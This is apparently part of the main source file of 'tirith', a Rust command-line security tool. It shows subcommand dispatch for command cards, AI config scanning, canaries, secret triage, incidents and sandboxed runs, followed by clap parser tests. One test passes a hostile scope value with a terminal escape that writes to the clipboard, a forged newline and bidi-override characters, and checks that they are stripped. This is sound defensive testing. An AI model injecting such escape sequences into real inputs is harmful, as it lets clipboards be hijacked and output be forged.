                        cli::command_card::sign(&key, &card, command.as_deref(), shell, json)
                    }
                    Err(error) => {
                        if json {
                            let _ = cli::write_json_stdout(
                                &serde_json::json!({ "error": error }),
                                "tirith command-card sign: failed to write JSON output",
                            );
                        } else {
                            eprintln!(
                                "tirith command-card sign: {}",
                                cli::sanitize_for_human_output(&error, false)
                            );
                        }
                        2
                    }
                }
            }
            CommandCardAction::Verify { card, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::command_card::verify(&card, json)
            }
            #[cfg(unix)]
            CommandCardAction::Fetch { url, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::command_card::fetch(&url, json)
            }
        },

        // Variant is `RepoCmd` (clippy `enum_variant_names` rejects a variant
        // ending in `Commands`); the CLI word is `commands` via `#[command(name)]`.
        Commands::RepoCmd { action } => match action {
            RepoCommandsAction::Init {
                force,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::commands::init(force, json)
            }
            RepoCommandsAction::List { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::commands::list(json)
            }
            RepoCommandsAction::Run {
                name,
                yes,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::commands::run(&name, yes, json)
            }
            RepoCommandsAction::Check {
                shell,
                format,
                json,
                cmd,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::commands::check(&cmd, &shell, json)
            }
        },

        Commands::Ai { action } => match action {
            AiAction::Scan { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::ai::scan(json)
            }
            AiAction::Diff { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::ai::diff(json)
            }
            AiAction::Quarantine {
                file,
                r#move,
                yes,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::ai::quarantine(&file, r#move, yes, json)
            }
            AiAction::ExplainConfig { file, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::ai::explain_config(&file, json)
            }
            AiAction::Snapshot {
                update,
                force,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::ai::snapshot(update, force, json)
            }
        },
        Commands::Canary { action } => match action {
            CanaryAction::Create {
                kind,
                callback_url,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::canary::create(&kind, callback_url, json)
            }
            CanaryAction::Status { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::canary::status(json)
            }
            CanaryAction::List { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::canary::list(json)
            }
            CanaryAction::Prune {
                id,
                yes,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::canary::prune(&id, yes, json)
            }
            CanaryAction::Rotate { id, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::canary::rotate(&id, json)
            }
        },

        // Guidance only: 0 network calls, no new RuleIds; tirith does NOT rotate.
        Commands::Secret { action } => match action {
            SecretAction::Triage {
                verbose,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::secret::triage(json, verbose)
            }
            SecretAction::Rotate {
                provider,
                verbose,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::secret::rotate(&provider, json, verbose)
            }
            SecretAction::Revoke {
                provider,
                verbose,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::secret::revoke(&provider, json, verbose)
            }
        },

        Commands::Incident { action } => match action {
            IncidentAction::Start {
                reason,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::incident::start(reason, json)
            }
            IncidentAction::Stop { yes, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::incident::stop(yes, json)
            }
            IncidentAction::Status { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::incident::status(json)
            }
            IncidentAction::Report { out, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::incident::report(out, json)
            }
        },

        Commands::VisualAudit {
            non_interactive,
            pairs,
            json,
        } => cli::visual_audit::run(non_interactive, pairs, json),

        Commands::Browser { action } => match action {
            BrowserAction::Host => cli::browser_host::run(),
            BrowserAction::InstallExtension {
                extension_id,
                browser,
                apply,
                json,
            } => match browser.parse::<cli::browser::Browser>() {
                Ok(browser) => cli::browser::install_extension(extension_id, browser, apply, json),
                // Invalid `--browser` is a usage error → exit 2 (like share/redact).
                Err(e) => {
                    eprintln!("tirith browser install-extension: {e}");
                    2
                }
            },
            BrowserAction::Audit {
                browser,
                profile,
                baseline,
                write_baseline,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::browser_audit::run(cli::browser_audit::AuditArgs {
                    browser,
                    profile,
                    baseline,
                    write_baseline,
                    json,
                })
            }
        },

        // `temp-run` and its hidden `sandbox-dir` alias share one impl.
        Commands::TempRun {
            copy_repo,
            strip_env,
            capsule,
            json,
            command,
        }
        | Commands::SandboxDir {
            copy_repo,
            strip_env,
            capsule,
            json,
            command,
        } => cli::temp_run::run(&command, copy_repo, strip_env, capsule, json),
    };

    std::process::exit(exit_code);
}

#[cfg(test)]
mod help_category_tests {
    #[test]
    fn retired_local_leaf_npm_routes_are_not_commands() {
        with_large_cli_stack(|| {
            use clap::Parser;
            for route in ["install-npm", "materialize"] {
                for action in [
                    vec!["plan", "package.tgz"],
                    vec!["apply", "11111111-1111-4111-8111-111111111111"],
                    vec!["--help"],
                ] {
                    let argv = ["tirith", "pkg", route].into_iter().chain(action);
                    let error = match super::Cli::try_parse_from(argv) {
                        Ok(_) => panic!("pkg {route} must not parse"),
                        Err(error) => error,
                    };
                    assert_eq!(
                        error.kind(),
                        clap::error::ErrorKind::InvalidSubcommand,
                        "pkg {route}"
                    );
                }
            }
            // The kept npm routes still parse.
            assert!(super::Cli::try_parse_from([
                "tirith",
                "pkg",
                "inspect",
                "package.tgz",
                "--ecosystem",
                "npm"
            ])
            .is_ok());
            assert!(super::Cli::try_parse_from(["tirith", "pkg", "attest-npm"]).is_ok());
        });
    }

    #[test]
    fn check_rejects_unknown_options_before_the_command() {
        with_large_cli_stack(|| {
            use clap::Parser;
            let parsed_command = |argv: &[&str]| match super::Cli::try_parse_from(argv) {
                Ok(Cli {
                    command: Commands::Shell(super::ShellCommands::Check { cmd, json, .. }),
                    ..
                }) => Ok((cmd, json)),
                Ok(_) => panic!("{argv:?} parsed as another command"),
                Err(error) => Err(error.kind()),
            };
            // An option `check` does not know is a usage error, never the
            // first word of the analysed command (the Hermes plugin's
            // capability probe relies on this), wherever it sits before
            // the command and `--`.
            for argv in [
                &[
                    "tirith",
                    "check",
                    "--json",
                    "--non-interactive",
                    "--shell",
                    "posix",
                    "--hermes-plugin-capability-probe",
                ][..],
                &["tirith", "check", "--offlin", "--", "curl", "x"],
                &["tirith", "check", "--json", "--bogus=1", "--", "ls"],
                &["tirith", "check", "-x", "--", "ls"],
                &["tirith", "check", "-x"],
            ] {
                assert_eq!(
                    parsed_command(argv),
                    Err(clap::error::ErrorKind::UnknownArgument),
                    "{argv:?}"
                );
            }
            // A command that starts with `-` still reaches analysis after `--`.
            assert_eq!(
                parsed_command(&["tirith", "check", "--", "--weird", "-x"]),
                Ok((vec!["--weird".to_string(), "-x".to_string()], false))
            );
            // After the first command word every later word belongs to the
            // command, including ones spelled like `check` options.
            assert_eq!(
                parsed_command(&["tirith", "check", "curl", "-fsSL", "https://x", "--json"]),
                Ok((
                    ["curl", "-fsSL", "https://x", "--json"]
                        .map(str::to_string)
                        .to_vec(),
                    false
                ))
            );
            assert_eq!(
                parsed_command(&["tirith", "check", "--json", "--", "ls", "--", "-la"]),
                Ok((["ls", "--", "-la"].map(str::to_string).to_vec(), true))
            );
            // Stdin form (no command words) still parses.
            assert_eq!(
                parsed_command(&["tirith", "check", "--json", "--shell", "posix"]),
                Ok((Vec::new(), true))
            );
        });
    }

    use super::{
        Cli, Commands, PkgAction, TrustAction, TrustMutationScope, TrustQueryScope,
        COMMANDS_BY_CATEGORY, LONG_AFTER_HELP, TASKS_HELP, TASKS_LIST,
    };
    use clap::{CommandFactory, Parser};

    fn with_large_cli_stack(test: impl FnOnce() + Send + 'static) {
        // Building or parsing the full debug clap tree exceeds the default
        // test-thread stack. Keep every parser regression on one explicit,
        // bounded stack instead of relying on a process-wide RUST_MIN_STACK.
        std::thread::Builder::new()
            .stack_size(16 * 1024 * 1024)
            .spawn(test)
            .expect("spawn CLI parser test on enlarged stack")
            .join()
            .expect("CLI parser test panicked");
    }

    #[test]
    fn dashboard_required_service_identity_is_canonical_and_global_to_open() {
        with_large_cli_stack(|| {
            let id = "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa";
            for args in [
                vec![
                    "tirith",
                    "dashboard",
                    "--require-service-id",
                    id,
                    "--no-browser",
                    "--json",
                ],
                vec![
                    "tirith",
                    "dashboard",
                    "open",
                    "--require-service-id",
                    id,
                    "--no-browser",
                    "--json",
                ],
                vec![
                    "tirith",
                    "dashboard",
                    "--require-service-id",
                    id,
                    "open",
                    "--json",
                ],
            ] {
                let parsed = Cli::try_parse_from(args).expect("required reuse parses");
                assert!(
                    matches!(parsed.command, Commands::Dashboard { require_service_id: Some(value), .. } if value == id)
                );
            }
            for bad in [
                "",
                "not-a-uuid",
                "00000000-0000-0000-0000-000000000000",
                "AAAAAAAA-AAAA-4AAA-8AAA-AAAAAAAAAAAA",
                "aaaaaaaaaaaa4aaa8aaaaaaaaaaaaaaa",
                "{aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa}",
                " aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa",
            ] {
                assert!(
                    Cli::try_parse_from(["tirith", "dashboard", "--require-service-id", bad])
                        .is_err(),
                    "{bad}"
                );
            }
            for args in [
                vec!["tirith", "dashboard"],
                vec!["tirith", "dashboard", "open"],
            ] {
                assert!(matches!(
                    Cli::try_parse_from(args).unwrap().command,
                    Commands::Dashboard {
                        require_service_id: None,
                        ..
                    }
                ));
            }
        });
    }

    /// Every non-hidden top-level command must appear in the categorized help
    /// block, so `tirith --help`'s overview never silently drifts from the real
    /// command set when a new subcommand is added.
    #[test]
    fn every_command_is_categorized() {
        with_large_cli_stack(|| {
            let cmd = Cli::command();
            for sub in cmd.get_subcommands() {
                if sub.is_hide_set() {
                    continue;
                }
                let name = sub.get_name();
                if name == "help" {
                    continue; // clap's auto-generated built-in
                }
                // Token-level match (not substring): a command name must appear
                // as a whole whitespace-delimited token, so e.g. `run` can't
                // false-pass by being a substring of `temp-run`.
                assert!(
                    COMMANDS_BY_CATEGORY
                        .split_whitespace()
                        .any(|tok| tok == name),
                    "command `{name}` is missing from COMMANDS_BY_CATEGORY — add it to a category"
                );
            }
        });
    }

    #[test]
    fn bare_tirith_prints_help_and_menu_is_not_a_command() {
        with_large_cli_stack(|| {
            // Bare `tirith` stays a clap usage error (exit 2) that shows help.
            let bare = Cli::try_parse_from(["tirith"])
                .err()
                .expect("bare tirith must not parse");
            assert_eq!(
                bare.kind(),
                clap::error::ErrorKind::DisplayHelpOnMissingArgumentOrSubcommand
            );
            assert_eq!(bare.exit_code(), 2);
            // The removed interactive menu is no longer a subcommand.
            let menu = Cli::try_parse_from(["tirith", "menu"])
                .err()
                .expect("tirith menu was removed");
            assert_eq!(menu.kind(), clap::error::ErrorKind::InvalidSubcommand);
            assert!(!COMMANDS_BY_CATEGORY
                .split_whitespace()
                .any(|tok| tok == "menu"));
            assert!(matches!(
                Cli::try_parse_from(["tirith", "status", "--json"])
                    .unwrap()
                    .command,
                Commands::Status { json: true, .. }
            ));
        });
    }

    /// Every `tirith ...` command named in the task list must parse against
    /// the real command tree, so the list cannot silently name a command that
    /// was renamed or removed. A line may hold several commands separated by
    /// `|`, `;` or parentheses; placeholders such as GRANT_ID stay literal
    /// positional values, and a trailing `--help` must reach clap's help.
    #[test]
    fn tasks_help_commands_parse() {
        with_large_cli_stack(|| {
            let task_lines: Vec<&str> = TASKS_HELP
                .lines()
                .filter(|line| line.starts_with("  "))
                .collect();
            assert!(
                (5..=15).contains(&task_lines.len()),
                "keep the task list short: {} task lines",
                task_lines.len()
            );
            let mut parsed = 0;
            for line in task_lines {
                let mut on_line = 0;
                for segment in line.split(['|', ';', '(', ')']) {
                    let Some(start) = segment.find("tirith ") else {
                        continue;
                    };
                    let argv: Vec<&str> = segment[start..].split_whitespace().collect();
                    match Cli::try_parse_from(&argv) {
                        Ok(_) => {}
                        Err(error)
                            if argv.last() == Some(&"--help")
                                && error.kind() == clap::error::ErrorKind::DisplayHelp => {}
                        Err(error) => panic!("task list command {argv:?} does not parse: {error}"),
                    }
                    on_line += 1;
                }
                assert!(on_line > 0, "task line names no command: {line:?}");
                parsed += on_line;
            }
            // The onboarding and dashboard entry points stay in the list.
            assert!(TASKS_HELP.contains("tirith onboard"));
            assert!(TASKS_HELP.contains("tirith dashboard"));
            assert!(parsed >= 12, "only {parsed} task commands parsed");
        });
    }

    fn help_text(argv: &[&str]) -> String {
        let error = Cli::try_parse_from(argv).err().expect("--help shows help");
        assert_eq!(error.kind(), clap::error::ErrorKind::DisplayHelp);
        error.to_string()
    }

    /// `tirith pkg --help` lists only examples that work: `pkg approve` and
    /// `pkg install` refuse on every host, so they are not offered as
    /// examples, and `pkg receipt` no longer names the removed package
    /// firewall.
    #[test]
    fn pkg_help_examples_and_receipt_text_match_behaviour() {
        with_large_cli_stack(|| {
            let help = help_text(&["tirith", "pkg", "--help"]);
            let examples: Vec<&str> = help
                .lines()
                .skip_while(|line| line.trim() != "Examples:")
                .skip(1)
                .take_while(|line| !line.trim().is_empty())
                .map(str::trim)
                .collect();
            assert!(examples.len() >= 3, "pkg examples: {examples:?}");
            for example in &examples {
                assert!(
                    !example.starts_with("tirith pkg approve")
                        && !example.starts_with("tirith pkg install"),
                    "pkg --help offers a refusing example: {example}"
                );
                let argv: Vec<&str> = example.split_whitespace().collect();
                Cli::try_parse_from(&argv)
                    .unwrap_or_else(|error| panic!("example {argv:?} does not parse: {error}"));
            }
            // The refusal itself stays documented.
            assert!(help.contains("private_input_execution_unqualified"));
            assert!(!help.contains("package-firewall"));

            let receipt = help_text(&["tirith", "pkg", "receipt", "--help"]);
            assert!(!receipt.contains("package-firewall"), "{receipt}");
            assert!(receipt.contains("artifact-scan receipts"), "{receipt}");
            assert!(receipt.contains("no new receipts are written"), "{receipt}");
        });
    }

    /// `tirith onboard --help` describes the real recommendation: the personal
    /// Balanced profile by default and with --repo, a legacy template only for
    /// --team / --ai-agent-heavy.
    #[test]
    fn onboard_help_describes_the_profile_recommendation() {
        with_large_cli_stack(|| {
            let help = help_text(&["tirith", "onboard", "--help"]);
            assert!(!help.contains("shipping policy templates"), "{help}");
            assert!(!help.contains("ci-strict"), "{help}");
            assert!(help.contains("Balanced protection"), "{help}");
            assert!(help.contains("tirith policy profile balanced"), "{help}");
            assert!(help.contains("legacy `startup`"), "{help}");
            for template in ["startup", "ai-agent-heavy"] {
                Cli::try_parse_from(["tirith", "policy", "init", "--template", template])
                    .unwrap_or_else(|error| panic!("template {template}: {error}"));
            }
        });
    }

    /// Bare `tirith`, `tirith -h` and `tirith --help` all show the task list;
    /// the long help also keeps the categorized command overview.
    #[test]
    fn task_list_shows_on_bare_short_and_long_help() {
        with_large_cli_stack(|| {
            let bare = Cli::try_parse_from(["tirith"])
                .err()
                .expect("bare tirith must not parse");
            assert_eq!(
                bare.kind(),
                clap::error::ErrorKind::DisplayHelpOnMissingArgumentOrSubcommand
            );
            assert!(bare.to_string().contains(TASKS_HELP));
            assert!(!bare.to_string().contains("COMMANDS BY CATEGORY"));

            let short = Cli::try_parse_from(["tirith", "-h"])
                .err()
                .expect("-h shows help");
            assert_eq!(short.kind(), clap::error::ErrorKind::DisplayHelp);
            assert!(short.to_string().contains(TASKS_HELP));

            let long = Cli::try_parse_from(["tirith", "--help"])
                .err()
                .expect("--help shows help");
            assert_eq!(long.kind(), clap::error::ErrorKind::DisplayHelp);
            let long = long.to_string();
            assert!(long.contains(TASKS_LIST));
            assert!(long.contains(COMMANDS_BY_CATEGORY));
            // The long help already holds the categories, so it drops the
            // short help's pointer to `--help`.
            assert!(!long.contains("Run `tirith --help`"));
            assert_eq!(
                LONG_AFTER_HELP,
                format!("{TASKS_LIST}\n\n{COMMANDS_BY_CATEGORY}")
            );
            assert!(TASKS_HELP.starts_with(TASKS_LIST));
        });
    }

    #[test]
    fn pkg_positionals_do_not_capture_known_options_after_values() {
        with_large_cli_stack(|| {
            let cli = Cli::try_parse_from([
                "tirith",
                "pkg",
                "install",
                "pip",
                "requests==2.31.0",
                "--target",
                "/tmp/tirith-pkg-target",
                "--yes",
                "--allow-degraded",
                "--json",
            ])
            .expect("known package options remain parseable after requirement specs");
            assert!(matches!(
                cli.command,
                Commands::Pkg {
                    action: PkgAction::Install {
                        requirements,
                        target: Some(target),
                        yes: true,
                        allow_degraded: true,
                        json: true,
                        ..
                    }
                } if requirements.len() == 1 && requirements[0] == "requests==2.31.0"
                    && target == std::path::Path::new("/tmp/tirith-pkg-target")
            ));

            let verify = Cli::try_parse_from([
                "tirith",
                "pkg",
                "verify-env",
                "--target",
                "/tmp/tirith-pkg-target",
                "requests",
                "--json",
            ])
            .expect("verify-env JSON remains parseable after package names");
            assert!(matches!(
                verify.command,
                Commands::Pkg {
                    action: PkgAction::VerifyEnv {
                        packages,
                        json: true,
                        ..
                    }
                } if packages.len() == 1 && packages[0] == "requests"
            ));
        });
    }

    #[test]
    fn trust_mutation_scope_is_typed_and_routes_unknown_values_to_safe_failure() {
        with_large_cli_stack(|| {
            let cli =
                Cli::try_parse_from(["tirith", "trust", "add", "example.com", "--scope", "repo"])
                    .unwrap();
            assert!(matches!(
                cli.command,
                Commands::Trust {
                    action: TrustAction::Add {
                        scope: TrustMutationScope::Repo,
                        ..
                    }
                }
            ));

            let cli =
                Cli::try_parse_from(["tirith", "trust", "remove", "example.com", "--scope", "all"])
                    .unwrap();
            assert!(matches!(
                cli.command,
                Commands::Trust {
                    action: TrustAction::Remove {
                        scope: TrustMutationScope::Invalid(ref value),
                        ..
                    }
                } if value == "all"
            ));

            let cli = Cli::try_parse_from([
                "tirith",
                "trust",
                "add",
                "example.com",
                "--scope",
                "repo\u{1b}]52;c;Y2xpcA\u{7}\nFORGED\u{202e}\u{200b}",
            ])
            .unwrap();
            let Commands::Trust {
                action:
                    TrustAction::Add {
                        scope: TrustMutationScope::Invalid(value),
                        ..
                    },
            } = cli.command
            else {
                panic!("hostile scope must route to the typed invalid variant");
            };
            for forbidden in ['\u{1b}', '\u{7}', '\u{202e}', '\u{200b}', '\n', '\r'] {
                assert!(!value.contains(forbidden));
            }
        });
    }

    #[test]
    fn trust_query_scope_routes_unknown_values_to_safe_failure() {
        with_large_cli_stack(|| {
            let cli = Cli::try_parse_from(["tirith", "trust", "list", "--scope", "all"]).unwrap();
            assert!(matches!(
                cli.command,
                Commands::Trust {
                    action: TrustAction::List {
                        scope: TrustQueryScope::All,
                        ..
                    }
                }
            ));
            let cli = Cli::try_parse_from(["tirith", "trust", "gc", "--scope", "staging"]).unwrap();
            assert!(matches!(
                cli.command,
                Commands::Trust {
                    action: TrustAction::Gc {
                        scope: TrustQueryScope::Invalid(ref value),
                        ..
                    }
                } if value == "staging"
            ));
        });
    }
}
